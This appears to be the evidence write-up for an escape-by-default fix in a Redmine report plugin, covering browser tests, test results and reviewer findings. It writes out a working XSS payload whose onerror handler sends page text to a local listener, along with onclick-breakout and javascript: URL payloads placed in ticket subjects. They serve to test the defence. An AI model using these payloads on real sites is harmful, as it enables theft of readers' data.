# Escape by default: evidence

Curator decision 2026-12-12: every Liquid output is HTML-escaped by default; printing markup on
purpose is explicit (`| raw`). This folder holds the browser evidence for the fix. All data is
synthetic: Redmine's own test fixtures (project "eCookbook", users jsmith/admin) plus the payload
below in issue 1's subject.

## What was measured

The payload, the coordinator's measured one, pointed at a local listener that stands in for an
outside host:

```html
<img src="data:," onerror="location='http://127.0.0.1:<port>/?d='+encodeURIComponent(document.body.innerText)">
```

`src="data:,"` rather than the coordinator's `src=x`: on this test install the asset resolver
refuses `x` and the report page shows *"This report was not produced: a file it refers to could
not be included"* (`asset_unresolved`) instead of a frame, so `src=x` never reaches a browser
here. A `data:` image passes the resolver and the frame's `img-src data:`, fails to decode, and
fires `onerror`.

The template is a plain `<li>{{ issue.subject }}</li>` loop, as production templates are written.
The browser is Chrome for Testing 158 (headless) driven by Capybara/Selenium as an unprivileged
user, against Redmine 7.0-stable on PostgreSQL in the test environment.
Test: `test/system/reporter_dashboards_escape_by_default_test.rb`, run with `RRD_SHOTS_DIR` set.

| | Code | Listener received | Shot |
|---|---|---|---|
| Before | `a96e0a8` (plugin lib at that commit, same test) | `GET /?d=Open%20issuesAdd%20ingredients%20categories…` — the report text ([log](report-page-before-listener.txt)); the frame shows the listener's `ok` | [report-page-before.png](report-page-before.png) |
| After | this change | nothing in 3 s ([log](report-page-after-listener.txt), empty); the subject is shown as text | [report-page-after.png](report-page-after.png) |
| Control | this change, the navigation written by the template **author** | `GET /?d=7%20issues…` ([log](author-script-control-listener.txt)) | [author-script-control.png](author-script-control.png) |

The control is what makes "nothing received" mean something: the same listener, the same frame,
the same navigation, issued by the author's own `<script>`, arrives. It is also the residual
risk Jan accepted on 2026-12-12 and that `docs/admin-guide.md` now states: a template author can
still send a reader's report elsewhere; ticket data no longer can.

## Red before green, per render path

Every render path has a test that puts the payload in ticket data (subject, description, a note,
the project name, the author's name) and asserts what reaches the reader. Run with the plugin's
`lib/` at `a96e0a8` and the new tests, each of them failed:

| Path | Test | On `a96e0a8` |
|---|---|---|
| Report page | `templates_controller_test#test_escape_by_default_on_the_report_page` | failed |
| Preview | `…#test_escape_by_default_in_the_preview` | failed |
| PDF | `…#test_escape_by_default_in_the_html_a_pdf_engine_is_handed` | failed |
| Dashboard widget | `reporter_project_pages_controller_test#test_escape_by_default_in_a_dashboard_widget` | failed |
| My page block | `my_page_block_test#test_escape_by_default_in_the_my_page_block` | failed |
| Ad-hoc mail | `mail_controller_test#test_escape_by_default_in_an_ad_hoc_mail` | failed: 422, render refused |
| Scheduled delivery | `scheduled_delivery_test#test_escape_by_default_in_a_scheduled_delivery` | failed: `asset_unresolved` |
| Share link | `share_link_flow_test#test_escape_by_default_in_the_document_a_share_link_serves` | failed: `asset_unresolved` |

The exchange bundle import has no render preview (it shows a plan), so it has no path test.

With `src=x` the old code did not produce a document at all, on screen or as a PDF: the asset
resolver met `<img src=x>` from the subject and failed the whole render (`asset_unresolved`).
So before this change any ticket writer could also stop a report (its page, its widget, every
scheduled delivery, mail and share link) by putting an image tag in a subject that report
printed. With a `data:` image it rendered and ran, as the browser run above shows.

`spec_liquid/output_escaping_spec.rb` on `a96e0a8`: 40 of 52 examples failed on Liquid 4.0.4 and 41 of 52 on 5.14.1 (the spec's first version; every hostile-field example among them). After: all green on both majors.

Screenshots are 1024 wide at device scale 1 (Capybara's default), taken by the test itself.

## Independent review, four passes

A fresh reviewer briefed to reject attacked the change four times. Every finding below became
an example in `spec_liquid/output_escaping_spec.rb` that failed on the code before its fix:

1. `| json` was safe-marked and broke out of attributes; `escape` then another filter escaped
   twice; captures carried entities into JSON and tag parameters; lint bypasses. Fixed: json/js
   print raw only inside `<script>`/`<style>`, safe-aware string filters, `text_of`.
2. The "inside a script" test was a regexp fooled by `<script>` in a comment, an attribute,
   a textarea, srcdoc, a capture or an untaken branch; `truncate` on markup let data become an
   attribute. Fixed: `Liquid::HtmlContext` (a tokenizer), truncate/case filters work on text.
3. Twelve more shapes (end-tag attributes, xmp/iframe/noscript/svg, branch resets inside a
   comment or attribute, markup the walk never read). Fixed: anything the tokenizer cannot
   model TAINTS the rest of the document (parse time and render time); taint only ever turns
   raw json into escaped json.
4. Tag names like `<script.x>` read as `script`. Fixed per the HTML spec.

## Final run, Redmine 7.0-stable, PostgreSQL 16, commit 9f1af35

| Suite | Result |
|---|---|
| rspec (DB-less) | 3437 examples, 0 failures, 118 pending |
| rspec adapter / golden corpus | 281 / 0 (9 pending); 217 / 0 |
| minitest unit / functional / integration | 694 / 0; 520 / 0; 70 / 0 |
| system (Chrome 158, chromedriver 158, unprivileged user) | 26 runs, 0 failures |
| spec_liquid, Liquid 4.0.4 and 5.14.1 | 515 / 0 (1 pending on 4: no echo tag) on both |
| script/gates/*.sh (CVE scripts and release.sh not run) | 17 of 17 rc=0 |

## Output policy (S1–S3, 2026-12-12, after "ook automatisch dichtzetten")

Escaping does not change where a link goes or what a handler runs, so these were measured with
a click, same listener, same browser.

| | On `138969b` | After |
|---|---|---|
| A ticket subject `');location='…/?d='+…;//` in `onclick="console.log('{{ issue.subject }}')"`, clicked | the listener received `GET /?d=log` ([log](onclick-before-listener.txt), [shot](onclick-before.png)) | nothing ([log](onclick-after-listener.txt), [shot](onclick-after.png)); the value is JS-escaped inside the string |
| A ticket subject `javascript:location='…'` in `href="{{ issue.subject }}"`, clicked | nothing ([log](javascript-url-before-listener.txt)) | nothing; the href is `#` ([shot](javascript-url-after.png)) |

**The `javascript:` row did not reach the listener even before.** Measured in Chromium 158 with
Playwright on a bare page: a clicked `javascript:` link inside an iframe with
`sandbox="allow-scripts"` (no `allow-same-origin`) does not run, with or without the frame's
CSP; the same link without the sandbox does. So on screen in Chromium the address from the
ticket was not executable. The engine refuses it anyway (other browsers are not measured here),
and the browser test is red on 138969b through its href assertion. One consequence for the
authoring guide's link table: its row "`href="javascript:…"` runs your script in the report" is
not what Chromium 158 does in this frame. Reported in round 2, corrected by decision on
2026-12-12 (`docs/DECISIONS-2026-12-12-escaping.md`).

`spec_liquid/output_policy_spec.rb`: 44 examples, 29 failed on 138969b (every hostile case);
the 15 that passed there are the ones that must keep working (https, mailto, relative,
`| json` in code, `| js` in a string, numbers, `| raw`, author literals).
